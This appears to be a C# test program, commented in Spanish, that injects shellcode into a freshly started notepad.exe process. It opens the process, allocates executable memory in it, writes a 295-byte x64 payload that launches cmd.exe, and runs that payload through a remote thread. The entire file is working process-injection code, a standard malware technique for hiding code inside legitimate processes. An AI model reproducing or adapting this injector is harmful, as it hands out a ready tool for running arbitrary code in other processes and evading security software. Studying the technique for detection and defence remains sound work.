using System;
using System.Collections.Generic;
using System.ComponentModel;
using System.Diagnostics;
using System.Linq;
using System.Net;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Threading.Tasks;

namespace appTest
{
    internal class Program
    {
        [DllImport("kernel32.dll", SetLastError = true)]
        static extern IntPtr OpenProcess(uint dwDesiredAccess,
                                   bool bInheritHandle,
                                   int dwProcessId);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr VirtualAllocEx(IntPtr hProcess,
                                                    IntPtr lpAddress,
                                                    UIntPtr dwSize,
                                                    uint flAllocationType,
                                                    uint flProtect);

        [DllImport("kernel32.dll")]
        public static extern IntPtr VirtualAlloc(IntPtr lpAddress,
                                         uint dwSize,
                                         uint flAllocationType,
                                         uint flProtect);


        [DllImport("kernel32.dll", SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        public static extern bool WriteProcessMemory(IntPtr hProcess,
                                                     IntPtr lpBaseAddress,
                                                     byte[] lpBuffer,
                                                     UIntPtr nSize,
                                                     out UIntPtr lpNumberOfBytesWritten);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool VirtualProtectEx(IntPtr hProcess, 
                                                    IntPtr lpAddress, 
                                                    UIntPtr dwSize,
                                                    uint flNewProtect, 
                                                    out uint lpflOldProtect);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool VirtualFreeEx(IntPtr hProcess, 
                                         IntPtr lpAddress,
                                         UIntPtr dwSize, 
                                         uint dwFreeType);
        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern IntPtr CreateRemoteThread(IntPtr hProcess,
                                                       IntPtr lpThreadAttributes,
                                                       UIntPtr dwStackSize,
                                                       IntPtr lpStartAddress,
                                                       IntPtr lpParameter,
                                                       uint dwCreationFlags,
                                                       out uint lpThreadId);


        // --- Constantes ---
        private const uint MEM_COMMIT = 0x00001000;
        private const uint MEM_RESERVE = 0x00002000;
        private const uint MEM_RELEASE = 0x00008000;

        private const uint PAGE_NOACCESS = 0x01;
        private const uint PAGE_READWRITE = 0x04;

        const uint PAGE_EXECUTE_READWRITE = 0x40;
        const uint PROCESS_QUERY_INFORMATION = 0x0400;
        const uint PROCESS_VM_READ = 0x0010;        
        const uint PROCESS_VM_WRITE = 0x0020;
        const uint PROCESS_VM_OPERATION = 0x0008;
        const uint PROCESS_CREATE_THREAD = 0x0002;
        static void Main(string[] args)
        {
            var pProc = Process.Start("notepad.exe");
            Console.WriteLine($"PID: {pProc.Id}");
            Console.WriteLine($"Count: {pProc.HandleCount}");
            Console.WriteLine($"App 64-bit: {Environment.Is64BitProcess}");


            // El shellcode
            byte[] shellcode = new byte[295] {0xfc,0x48,0x83,0xe4,0xf0,0xe8,
            0xc0,0x00,0x00,0x00,0x41,0x51,0x41,0x50,0x52,0x51,0x56,0x48,
            0x31,0xd2,0x65,0x48,0x8b,0x52,0x60,0x48,0x8b,0x52,0x18,0x48,
            0x8b,0x52,0x20,0x48,0x8b,0x72,0x50,0x48,0x0f,0xb7,0x4a,0x4a,
            0x4d,0x31,0xc9,0x48,0x31,0xc0,0xac,0x3c,0x61,0x7c,0x02,0x2c,
            0x20,0x41,0xc1,0xc9,0x0d,0x41,0x01,0xc1,0xe2,0xed,0x52,0x41,
            0x51,0x48,0x8b,0x52,0x20,0x8b,0x42,0x3c,0x48,0x01,0xd0,0x8b,
            0x80,0x88,0x00,0x00,0x00,0x48,0x85,0xc0,0x74,0x67,0x48,0x01,
            0xd0,0x50,0x8b,0x48,0x18,0x44,0x8b,0x40,0x20,0x49,0x01,0xd0,
            0xe3,0x56,0x48,0xff,0xc9,0x41,0x8b,0x34,0x88,0x48,0x01,0xd6,
            0x4d,0x31,0xc9,0x48,0x31,0xc0,0xac,0x41,0xc1,0xc9,0x0d,0x41,
            0x01,0xc1,0x38,0xe0,0x75,0xf1,0x4c,0x03,0x4c,0x24,0x08,0x45,
            0x39,0xd1,0x75,0xd8,0x58,0x44,0x8b,0x40,0x24,0x49,0x01,0xd0,
            0x66,0x41,0x8b,0x0c,0x48,0x44,0x8b,0x40,0x1c,0x49,0x01,0xd0,
            0x41,0x8b,0x04,0x88,0x48,0x01,0xd0,0x41,0x58,0x41,0x58,0x5e,
            0x59,0x5a,0x41,0x58,0x41,0x59,0x41,0x5a,0x48,0x83,0xec,0x20,
            0x41,0x52,0xff,0xe0,0x58,0x41,0x59,0x5a,0x48,0x8b,0x12,0xe9,
            0x57,0xff,0xff,0xff,0x5d,0x48,0xba,0x01,0x00,0x00,0x00,0x00,
            0x00,0x00,0x00,0x48,0x8d,0x8d,0x01,0x01,0x00,0x00,0x41,0xba,
            0x31,0x8b,0x6f,0x87,0xff,0xd5,0xbb,0x9b,0xdb,0x31,0xf0,0x41,
            0xba,0xa6,0x95,0xbd,0x9d,0xff,0xd5,0x48,0x83,0xc4,0x28,0x3c,
            0x06,0x7c,0x0a,0x80,0xfb,0xe0,0x75,0x05,0xbb,0x47,0x13,0x72,
            0x6f,0x6a,0x00,0x59,0x41,0x89,0xda,0xff,0xd5,0x43,0x3a,0x5c,
            0x57,0x69,0x6e,0x64,0x6f,0x77,0x73,0x5c,0x53,0x79,0x73,0x74,
            0x65,0x6d,0x33,0x32,0x5c,0x63,0x6d,0x64,0x2e,0x65,0x78,0x65,
            0x00};



            // 1) HANDLE con TODOS los permisos necesarios
            IntPtr hHandle = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION |
                                         PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ,
                                         false,
                                         pProc.Id);

            if (hHandle == IntPtr.Zero)
            {
                Console.WriteLine($"OpenProcess error: {Marshal.GetLastWin32Error()}");
                return;
            }
            Console.WriteLine($"HANDLE: 0x{hHandle.ToInt64():X}");

            // 2) Reservar memoria EJECUTABLE            
            IntPtr block;
            try
            {
                block = ReserveAndCommit(hHandle, Math.Max(shellcode.Length, 0x1000), executable: true);
                Console.WriteLine($"Address: 0x{block.ToInt64():X}");

                // test en memoria 
                //WriteBytes(hHandle, block, new byte[] { 0x90, 0x90, 0xC3});

                // 3) Copiar el shellcode
                WriteBytes(hHandle, block, shellcode);


                // Comprobar Memoria
                //bool success = VirtualFreeEx(hHandle, block, UIntPtr.Zero, MEM_RELEASE);
                //Console.WriteLine($"EL estado de memoria: {success}");
                // Ejecutarlo
                IntPtr hThread = CreateRemoteThread(
                hHandle,
                IntPtr.Zero,
                UIntPtr.Zero,
                block,
                IntPtr.Zero,
                0,
                out uint tid);

                // test en memoria 
                //WriteBytes(hHandle, block, new byte[] { 0x90, 0x90, 0xC3});
            }
            catch (Win32Exception ex)
            {
                Console.WriteLine($"ERR = {ex.NativeErrorCode} (0x{ex.NativeErrorCode:X}) -> {ex.Message}");
            }
            

            // Modificando el permiso
            //VirtualProtectEx(h, block, (UIntPtr)(uint)shellcode.Length,
            //PAGE_EXECUTE_READWRITE, out _);

            Console.ReadLine();            


        }

        public static IntPtr ReserveAndCommit(IntPtr hProcess, int size,
                                      bool executable = true)
        {
            uint protect = executable ? PAGE_EXECUTE_READWRITE : PAGE_READWRITE;

            // lpAddress = IntPtr.Zero -> el sistema elige la dirección.
            IntPtr addr = VirtualAllocEx(
                hProcess,
                IntPtr.Zero,
                (UIntPtr)(uint)size,
                MEM_COMMIT | MEM_RESERVE,
                protect);

            if (addr == IntPtr.Zero)
                throw new Win32Exception(Marshal.GetLastWin32Error(),
                    "VirtualAllocEx falló");
            if (addr == IntPtr.Zero)
            {
                Console.WriteLine(
                    $"Error: {Marshal.GetLastWin32Error()}");
            }
            else
            {
                Console.WriteLine(
                    $"Address: 0x{addr.ToInt64():X}");

                Console.WriteLine(
                    $"Pointer size: {IntPtr.Size} bytes");
            }
            return addr;
        }
        public static void WriteBytes(IntPtr hProcess, IntPtr address, byte[] data)
        {

            if (!WriteProcessMemory(
                    hProcess, address, data,
                    (UIntPtr)(uint)data.Length,
                    out UIntPtr written))
            {
                throw new Win32Exception(Marshal.GetLastWin32Error(),
                    "WriteProcessMemory falló");
            }

            if ((ulong)written != (ulong)data.Length)
                throw new InvalidOperationException(
                    $"Escritos {written} de {data.Length} bytes (escritura parcial).");

        }
    }
}
